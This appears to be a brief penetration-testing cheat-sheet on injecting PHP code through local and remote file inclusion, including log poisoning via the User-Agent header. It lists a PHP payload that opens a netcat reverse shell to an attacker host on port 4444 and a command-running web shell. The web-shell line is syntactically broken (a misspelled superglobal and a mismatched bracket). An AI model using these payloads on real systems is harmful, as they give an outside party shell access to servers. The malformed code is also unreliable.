## Goals
* To inject code into victims with LFI and RFI

## PHP
Can inject into parameters or User-Agent (log possioning)
* `<?php echo shell_exec("nc -nv attacker-ip 4444 -e /bin/bash");?>`
* `<?php echo(exec($GET['cmd')); ?>`
